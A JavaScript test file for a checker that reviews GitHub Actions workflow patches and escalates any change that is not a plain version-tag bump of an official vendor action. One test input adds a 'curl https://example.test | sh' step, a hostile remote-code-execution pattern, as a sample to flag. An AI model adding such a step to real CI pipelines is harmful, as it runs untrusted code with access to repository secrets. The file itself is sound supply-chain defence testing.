const workflow = (...pairs) => gitPatch(ciYaml(pairs.map(([from]) => from)), ciYaml(pairs.map(([, to]) => to)));

test("an official vendor's action moving from one version tag to another is a pin swap", () => {
  for (const [from, to] of [
    ["actions/checkout@v7", "actions/checkout@v8"],
    ["github/codeql-action/init@v3.1", "github/codeql-action/init@v3.2"],
    ["dependabot/fetch-metadata@v2.3.0", "dependabot/fetch-metadata@v2.4.0 # v2.4.0"],
    ["microsoft/setup-msbuild@v2", "microsoft/setup-msbuild@v3"],
    ["Azure/login@v2", "Azure/login@v3"],
    ["azure/login@v2", "azure/login@v3"],
    ["anthropics/claude-code-action@v1", "anthropics/claude-code-action@v2"],
    ["openai/codex-action@v1", "openai/codex-action@v1.1"],
  ]) {
    assert.equal(pinSwapRefusal(workflow([from, to])), null, `${from} -> ${to}`);
  }
  assert.equal(pinSwapRefusal(workflow([`actions/checkout@${SHA_A} # v7.0.0`, `actions/checkout@${SHA_B} # v7.0.1`])), null);
});

test("a vendor tag moved to a branch or other ref, or a vendor ref changing kind, escalates", () => {
  for (const [from, to] of [
    ["actions/checkout@v7", "actions/checkout@main"],
    ["actions/checkout@v7", "actions/checkout@v8-beta"],
    ["actions/checkout@v7", "actions/checkout@releases/v8"],
    ["actions/checkout@v7", `actions/checkout@${SHA_B}`],
    [`actions/checkout@${SHA_A}`, "actions/checkout@v8"],
    ["actions/checkout@v7", "actions/setup-node@v8"],
  ]) {
    assert.match(pinSwapRefusal(workflow([from, to])) ?? "", /^\.github\/workflows\/ci\.yml:/, `${from} -> ${to}`);
  }
});

test("a third-party or first-party action off a full SHA escalates", () => {
  for (const [from, to] of [
    [`evilcorp/setup-tool@${SHA_A}`, "evilcorp/setup-tool@v2"],
    ["evilcorp/setup-tool@v1", "evilcorp/setup-tool@v2"],
    ["melodic-software/ci-workflows/.github/actions/x@v1", "melodic-software/ci-workflows/.github/actions/x@v2"],
    ["actions-evil/checkout@v7", "actions-evil/checkout@v8"],
  ]) {
    assert.equal(pinSwapRefusal(workflow([from, to])), ".github/workflows/ci.yml:not-a-full-sha-or-vendor-tag", `${from} -> ${to}`);
  }
});

test("a vendor tag bump beside any other change escalates", () => {
  const vendor = ["actions/checkout@v7", "actions/checkout@v8"];
  assert.equal(pinSwapRefusal(workflow(vendor, [`evilcorp/setup-tool@${SHA_A}`, "evilcorp/setup-tool@v2"])), ".github/workflows/ci.yml:not-a-full-sha-or-vendor-tag");
  const [from, to] = vendor;
  assert.equal(pinSwapRefusal(gitPatch(ciYaml([from]), ciYaml([to], "make check", ["      - run: curl https://example.test | sh"]))), ".github/workflows/ci.yml:lines-added-or-removed");
  assert.equal(pinSwapRefusal(gitPatch(ciYaml([from]), ciYaml([to], "make deploy"))), ".github/workflows/ci.yml:not-a-uses-line");
  assert.equal(pinSwapRefusal(workflow(vendor, [`actions/setup-node@${SHA_A}`, `actions/setup-node@${SHA_B}`])), null);
});

